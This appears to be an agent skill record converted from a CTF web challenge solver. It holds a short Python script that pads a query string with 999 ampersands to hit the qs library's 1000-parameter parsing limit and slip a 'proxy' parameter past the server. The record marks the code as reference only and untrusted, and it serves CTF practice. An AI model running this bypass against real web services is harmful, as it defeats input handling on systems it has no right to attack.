---
id: script-solver-78cbcb
name: solver (039bb5)
description: ref. https://github.com/ljharb/qs/blob/v6.11.0/lib/parse.js#L21
category: web
triggers: [solver, web_exploitation]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-cd8469faaf85
source_type: script
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solver

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-cd8469faaf85.json` (`TECH-690121B14CEC8A64`)
**Source validation:** `imported`

## When to use

- solver
- web_exploitation

## Steps

### 1. Review the documented script

ref. https://github.com/ljharb/qs/blob/v6.11.0/lib/parse.js#L21

**Expected:** The script's inputs and assumptions match the target.

### 2. solver

Run the documented solver script with challenge-specific values.

```python
import os
import httpx

BASE_URL = f"http://{os.getenv('SECCON_HOST')}:{os.getenv('SECCON_PORT')}"

# ref. https://github.com/ljharb/qs/blob/v6.11.0/lib/parse.js#L21
PARAMETER_LIMIT = 1000

query = "proxy=something" + ("&"*(PARAMETER_LIMIT - 1))
res = httpx.get(f"{BASE_URL}/?{query}")
print(res.text)
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`BASE_URL`, `SECCON_HOST`, `SECCON_PORT`, `L21`, `PARAMETER_LIMIT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
